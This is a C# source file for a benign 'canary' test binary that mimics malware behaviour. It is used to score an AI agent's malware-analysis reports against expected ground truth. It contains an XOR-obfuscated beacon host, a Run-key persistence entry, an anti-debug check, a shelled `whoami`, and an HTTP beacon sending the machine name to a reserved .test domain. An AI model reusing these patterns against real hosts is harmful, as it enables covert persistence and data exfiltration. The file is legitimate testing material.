// MalLabCanary - a BENIGN test binary with known "malware-like" behaviour, used to validate the MalLab pipeline.
// Every behaviour below is listed in expected.json so the agent's report can be scored against ground truth.
// Harmless: it only touches HKCU\...\Run, %APPDATA%\MalLabCanary, a DNS lookup and an HTTP GET to a reserved
// .test domain (answered by FakeNet-NG in the lab), and runs `whoami`. Relaunching with --noop exits immediately.
//
// Build (host, .NET Framework 4.x compiler ships with Windows):
//   C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe /nologo /target:winexe /out:MalLabCanary.exe MalLabCanary.cs
using System;
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Runtime.InteropServices;
using System.Threading;
using Microsoft.Win32;

internal static class MalLabCanary
{
    [DllImport("kernel32.dll")]
    private static extern bool IsDebuggerPresent();

    // "beacon.mallab-canary.test" XOR 0x5A  (string obfuscation -> T1027 / T1140 when decoded)
    private static readonly byte[] EncHost = {
        0x38, 0x3F, 0x3B, 0x39, 0x35, 0x34, 0x74, 0x37, 0x3B, 0x36, 0x36, 0x3B, 0x38, 0x77, 0x39, 0x3B,
        0x34, 0x3B, 0x28, 0x23, 0x74, 0x2E, 0x3F, 0x29, 0x2E };

    private static string Xor(byte[] data, byte key)
    {
        var chars = new char[data.Length];
        for (int i = 0; i < data.Length; i++) chars[i] = (char)(data[i] ^ key);
        return new string(chars);
    }

    private static void Main(string[] args)
    {
        if (args.Length > 0 && args[0] == "--noop") return;      // persistence relaunch is inert

        bool created;
        using (var mutex = new Mutex(true, @"Global\MalLabCanary_Mutex_7f3a", out created))
        {
            if (!created) return;                                   // single-instance mutex (IOC)

            // Anti-debug CHECK only (T1622). Behaviour is identical either way - the agent should report the check,
            // and should NOT claim evasion.
            bool dbg = IsDebuggerPresent();

            Thread.Sleep(3000);                                     // short delay

            string dir = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), "MalLabCanary");
            Directory.CreateDirectory(dir);
            File.WriteAllText(Path.Combine(dir, "canary_beacon.txt"),
                "MALLAB-CANARY host=" + Environment.MachineName + " dbg=" + dbg);

            string self = System.Reflection.Assembly.GetExecutingAssembly().Location;
            using (var run = Registry.CurrentUser.OpenSubKey(@"Software\Microsoft\Windows\CurrentVersion\Run", true))
            {
                if (run != null) run.SetValue("MalLabCanaryUpdater", "\"" + self + "\" --noop");   // T1547.001
            }

            try
            {
                var psi = new ProcessStartInfo("cmd.exe", "/c whoami > \"" + Path.Combine(dir, "who.txt") + "\"")
                { CreateNoWindow = true, UseShellExecute = false };
                using (var p = Process.Start(psi)) { p.WaitForExit(10000); }                       // T1059.003 + T1033
            }
            catch { }

            string host = Xor(EncHost, 0x5A);
            try { Dns.GetHostAddresses(host); } catch { }
            try
            {
                using (var wc = new WebClient())
                {
                    wc.Headers.Add("User-Agent", "MalLabCanary/1.0 (beacon)");
                    wc.DownloadString("http://" + host + "/gate.php?id=" + Uri.EscapeDataString(Environment.MachineName));  // T1071.001
                }
            }
            catch { }

            Thread.Sleep(5000);
        }
    }
}
